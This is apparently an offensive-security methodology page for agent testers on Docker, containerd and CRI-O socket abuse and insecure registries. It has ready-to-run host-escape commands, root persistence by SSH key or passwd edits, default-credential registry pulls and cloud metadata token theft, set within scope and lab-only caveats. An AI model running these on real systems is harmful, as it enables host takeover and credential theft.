
# Containers Docker Sockets & Registry — Runtime-Socket Authority, Insecure Registries

Operator-provisioned tools used here: check `command -v docker ctr crictl`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats: see `containers-methodology`. This page
assumes a runtime socket reachable from the foothold (mounted, or a remote API port) or network reach to a registry. Run `references/docker-fingerprint.md` Step 0 first: it shows which sockets and mounts exist. A confirmed host-mount create is root-on-host: host-level severity, not container-scoped.

## Docker socket exposure

For both variants below, use the Docker API to create and start a new container with the host's root filesystem bind-mounted in, then `chroot` into it for a root shell on the host.

**Mounted `/var/run/docker.sock` inside a container** (common with management tools like Portainer) hands whoever's inside full control over the host's Docker daemon:

```bash
curl --unix-socket /var/run/docker.sock http://127.0.0.1/containers/json
curl -XPOST --unix-socket /var/run/docker.sock -d '{"Image":"nginx"}' \
  -H 'Content-Type: application/json' http://localhost/containers/create
curl -XPOST --unix-socket /var/run/docker.sock http://localhost/containers/<id>/start
```

[**brompwnie/ed**](https://github.com/brompwnie/ed) automates discovery and exploitation of a reachable socket end to end (`./ed_linux_amd64 -path=/var/run/ -autopwn=true`), landing in a `chroot /host` shell. deepce does the same with `--exploit SOCK --shadow`, or runs one command with `--exploit DOCKER --command "..."`.

**An open, unauthenticated remote Docker API port** (daemon started with `-H tcp://0.0.0.0:<port>`, commonly 2375/2376) is the same primitive over the network — `nmap -sCV -p 2375,2376 <target>` fingerprints it via the `docker-version` script:

```bash
export DOCKER_HOST=tcp://<target>:2376
docker run --rm -it -v /:/mnt -u 0 ubuntu bash   # host filesystem mounted at /mnt

# or drive the raw API directly, including against a TLS-fronted daemon:
curl --insecure -X POST -H "Content-Type: application/json" \
  https://<target>:2376/containers/create?name=pwn \
  -d '{"Image":"alpine","Cmd":["tail","-f","/dev/null"],"Binds":["/:/mnt"],"Privileged":true}'
```

From the mounted host filesystem, persistence is a file write — an SSH key under `/root/.ssh`, or a new root entry in `/etc/passwd`.

## Which socket, whose authority — Docker, rootless Docker, Podman, containerd, CRI-O

Prove the endpoint with a read-only call first, then decide what creating a container with a host mount would give you:

| Endpoint | Probe (read-only) | Authority a create-container call carries |
|---|---|---|
| Docker Engine socket `/var/run/docker.sock` (`/run/docker.sock`); remote `tcp://…:2375` (plain) / `2376` (TLS) | `curl --unix-socket /var/run/docker.sock http://localhost/version` | **host root** (the engine runs as root; membership of the `docker` group is root-equivalent) |
| Rootless Docker `$XDG_RUNTIME_DIR/docker.sock` (e.g. `/run/user/1000/docker.sock`) | same, with that path | only the **unprivileged user** that runs the daemon (its container root maps to that user's subordinate ids): not host root without a second step |
| Podman rootful `/run/podman/podman.sock` | `curl --unix-socket /run/podman/podman.sock http://localhost/_ping` (Docker-compatible API; native API under `/v4.0.0/libpod/`) | host root |
| Podman rootless `$XDG_RUNTIME_DIR/podman/podman.sock` | same, with that path | the unprivileged user |
| containerd `/run/containerd/containerd.sock` (gRPC) | `ctr -a /run/containerd/containerd.sock version`; `ctr -a … -n k8s.io containers ls` | host root; Kubernetes nodes keep their pods in namespace `k8s.io` |
| CRI endpoints: containerd's CRI plugin (same socket), CRI-O `/var/run/crio/crio.sock`, `cri-dockerd` `/var/run/cri-dockerd.sock` | `crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps` | host root; a pod/container config with a `hostPath` of `/` is the equivalent of the Docker bind mount |
| Docker Desktop's engine API inside its VM (`192.168.65.7:2375` by default) | from a container: `curl -s http://192.168.65.7:2375/version` | engine control; **CVE-2025-9074**: containers could reach it unauthenticated, fixed in Docker Desktop 4.44.3. A lab/owned developer machine only |

Reaching a socket from inside a container needs it mounted (`findmnt`) **and** permission for your uid (a `root:docker 0660` socket is unusable to a non-root container user). Containerd example once the probe works (an image already on the node avoids a registry pull; `ctr images ls`):

```bash
ctr -a /run/containerd/containerd.sock -n k8s.io images ls
ctr -a /run/containerd/containerd.sock run --rm --privileged \
  --mount type=bind,src=/,dst=/host,options=rbind:rw <image-present-on-node> esc chroot /host id
```

On a real host the create step is the `state-change` item: a canary file under the mounted root, removed afterwards (`record_cleanup`), not a shell change. A pod that mounts a runtime socket via `hostPath` (monitoring, build and CI agents commonly do) is a pod-to-node escape: `skill_ref('kubernetes-methodology', 'node-escape-postex')`.

## Insecure Docker registry

Fingerprint a registry via its `Docker-Distribution-Api-Version`
response header, then enumerate without credentials if the API allows
it:

```bash
curl -s -k --user "admin:admin" https://<registry>/v2/_catalog
curl -s -k --user "admin:admin" https://<registry>/v2/<image>/tags/list
curl -s -k --user "admin:admin" https://<registry>/v2/<image>/manifests/latest
curl -s -k --user "admin:admin" https://<registry>/v2/<image>/blobs/sha256:<digest> -o out.tar.gz
```

[NotSoSecure/docker_fetch](https://github.com/NotSoSecure/docker_fetch) automates pulling every image/tag from a reachable registry. With valid or default credentials, `docker login`/`docker pull`/`docker run` against the registry directly is often simpler than the raw API.

**Cloud-hosted registries via stolen metadata credentials.** A registry like GCR authenticates with a normal cloud OAuth token — with SSRF or code execution on a cloud instance, the metadata-server credential-theft techniques in each cloud provider's compute reference (`skill_ref('cloud-aws-methodology', 'compute-ec2-access')`, `skill_ref('cloud-azure-methodology', 'compute-vms')`, `skill_ref('cloud-gcp-methodology', 'compute-engine')`) produce a token usable here directly:

```bash
curl -H "Metadata-Flavor: Google" \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
docker login -u oauth2accesstoken -p "<access-token>" https://gcr.io
```

## A registry that asks for the client's credential

**Assumption:** a registry client, mirror or pull-through cache sends its upstream credential only to the upstream it was configured with. The registry token protocol lets the server's `401` name the token endpoint (`WWW-Authenticate: Bearer realm=...`), and a client that follows it anywhere hands the credential to whoever controls that answer.

**Signal:** a mirror or cache holding upstream credentials (`proxy.remoteurl` with a username in its config); a tool that pulls from a registry you can name while logged in.

**Test:** with an owned upstream and canary credential: point a lab cache, or the tool under test, at a listener (`listener_request`) that answers `401` with a realm on a second owned host, and request one pull. Never redirect a production cache.

**Proof:** the second host receives an `Authorization` header carrying the credential.

**Not it:** anonymous pulls; no header at the second host; a realm on another host refused.

**Siblings:** manifest and layer URLs that send the client elsewhere with its headers; a hostile registry steering the client's requests (SSRF).

## Next steps

- Cloud instance of the socket-to-host chain (Cloud Workstations) + metadata theft → `skill_ref('cloud-gcp-methodology', 'compute-gke-cloudshell')`
- Image/registry supply-chain risk upstream of registry abuse → `cicd-methodology` `skill_ref('cicd-methodology', 'scm-secret-scanning-build-context')`
